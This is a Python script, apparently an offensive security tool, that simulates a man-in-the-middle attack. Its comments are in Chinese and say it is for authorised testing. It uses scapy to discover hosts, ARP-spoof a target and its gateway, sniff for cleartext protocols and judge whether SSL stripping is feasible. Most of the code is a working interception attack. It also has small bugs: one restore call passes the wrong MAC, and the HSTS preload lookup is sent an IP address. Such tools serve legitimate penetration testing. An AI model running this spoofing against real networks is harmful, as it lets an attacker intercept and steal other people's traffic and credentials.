#!/usr/bin/env python3
# 仅适用于授权的渗透测试和实验室环境
"""中间人攻击模拟智能体 - 测试网络防御对抗 ARP 欺骗和流量拦截的能力。"""

import json
import logging
import argparse
import subprocess
from datetime import datetime

from scapy.all import ARP, Ether, srp, send, sniff, IP, TCP, get_if_hwaddr, conf

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
logger = logging.getLogger(__name__)


def get_mac(ip_address):
    """使用 ARP 请求解析 IP 的 MAC 地址。"""
    arp_request = ARP(pdst=ip_address)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    packet = broadcast / arp_request
    answered, _ = srp(packet, timeout=3, verbose=False)
    if answered:
        return answered[0][1].hwsrc
    return None


def discover_hosts(network_cidr):
    """通过 ARP 扫描发现网络上的活跃主机。"""
    arp_request = ARP(pdst=network_cidr)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    answered, _ = srp(broadcast / arp_request, timeout=5, verbose=False)
    hosts = []
    for sent, received in answered:
        hosts.append({"ip": received.psrc, "mac": received.hwsrc})
    logger.info("Discovered %d hosts on %s", len(hosts), network_cidr)
    return hosts


def arp_spoof(target_ip, spoof_ip, target_mac):
    """发送 ARP 欺骗数据包以重定向流量。"""
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    send(packet, verbose=False)


def arp_restore(target_ip, gateway_ip, target_mac, gateway_mac):
    """测试后恢复原始 ARP 表。"""
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac)
    send(packet, count=5, verbose=False)
    logger.info("ARP tables restored for %s", target_ip)


def detect_cleartext_protocols(interface, duration=30):
    """嗅探流量中的明文协议使用（HTTP、FTP、Telnet、SMTP）。"""
    cleartext_ports = {80: "HTTP", 21: "FTP", 23: "Telnet", 25: "SMTP", 110: "POP3", 143: "IMAP"}
    findings = []

    def packet_callback(pkt):
        if pkt.haslayer(TCP) and pkt.haslayer(IP):
            dport = pkt[TCP].dport
            sport = pkt[TCP].sport
            for port, proto in cleartext_ports.items():
                if dport == port or sport == port:
                    findings.append({
                        "protocol": proto,
                        "src": pkt[IP].src,
                        "dst": pkt[IP].dst,
                        "port": port,
                    })

    logger.info("Sniffing for cleartext protocols on %s for %ds", interface, duration)
    sniff(iface=interface, prn=packet_callback, timeout=duration, store=False)
    unique = {f"{f['protocol']}:{f['src']}:{f['dst']}" for f in findings}
    logger.info("Detected %d cleartext protocol flows", len(unique))
    return findings


def check_hsts_enforcement(target_url):
    """检查目标是否强制执行 HSTS 头部。"""
    import requests
    try:
        resp = requests.get(target_url, timeout=10, verify=False)
        hsts = resp.headers.get("Strict-Transport-Security", "")
        return {
            "url": target_url,
            "hsts_present": bool(hsts),
            "hsts_value": hsts,
            "vulnerable": not bool(hsts),
        }
    except Exception as e:
        return {"url": target_url, "error": str(e)}


def test_ssl_stripping_potential(target_ip, gateway_ip):
    """通过检查 HSTS 预加载状态评估 SSL 剥离的可行性。"""
    import requests
    try:
        resp = requests.get(
            f"https://hstspreload.org/api/v2/status?domain={target_ip}",
            timeout=10,
        )
        if resp.status_code == 200:
            data = resp.json()
            return {
                "target": target_ip,
                "preloaded": data.get("status") == "preloaded",
                "ssl_strip_feasible": data.get("status") != "preloaded",
            }
    except Exception:
        pass
    return {"target": target_ip, "preloaded": False, "ssl_strip_feasible": True}


def run_mitm_simulation(target_ip, gateway_ip, interface, duration=30):
    """运行受控的中间人攻击模拟，含 ARP 欺骗和明文检测。"""
    target_mac = get_mac(target_ip)
    gateway_mac = get_mac(gateway_ip)

    if not target_mac or not gateway_mac:
        logger.error("Could not resolve MAC addresses")
        return None

    logger.info("Starting MITM simulation: target=%s gateway=%s", target_ip, gateway_ip)
    results = {"target": target_ip, "gateway": gateway_ip, "target_mac": target_mac}

    try:
        for _ in range(duration):
            arp_spoof(target_ip, gateway_ip, target_mac)
            arp_spoof(gateway_ip, target_ip, gateway_mac)
            __import__("time").sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        arp_restore(target_ip, gateway_ip, target_mac, gateway_mac)
        arp_restore(gateway_ip, target_ip, gateway_mac, gateway_mac)

    results["status"] = "completed"
    return results


def generate_report(hosts, cleartext, hsts_results, simulation):
    """生成中间人攻击评估报告。"""
    report = {
        "timestamp": datetime.utcnow().isoformat(),
        "hosts_discovered": hosts,
        "cleartext_protocols": cleartext,
        "hsts_checks": hsts_results,
        "simulation_results": simulation,
    }
    print(json.dumps(report, indent=2))
    return report


def main():
    parser = argparse.ArgumentParser(description="中间人攻击模拟智能体")
    parser.add_argument("--network", help="用于主机发现的网络 CIDR（例如 192.168.1.0/24）")
    parser.add_argument("--target", help="用于中间人攻击模拟的目标 IP")
    parser.add_argument("--gateway", help="网关 IP")
    parser.add_argument("--interface", default="eth0", help="网络接口")
    parser.add_argument("--duration", type=int, default=30, help="嗅探持续时间（秒）")
    parser.add_argument("--output", default="mitm_report.json")
    args = parser.parse_args()

    hosts = discover_hosts(args.network) if args.network else []
    cleartext = detect_cleartext_protocols(args.interface, args.duration)

    hsts_results = []
    simulation = None

    if args.target and args.gateway:
        simulation = run_mitm_simulation(args.target, args.gateway, args.interface, args.duration)

    report = generate_report(hosts, cleartext, hsts_results, simulation)
    with open(args.output, "w") as f:
        json.dump(report, f, indent=2)
    logger.info("Report saved to %s", args.output)


if __name__ == "__main__":
    main()
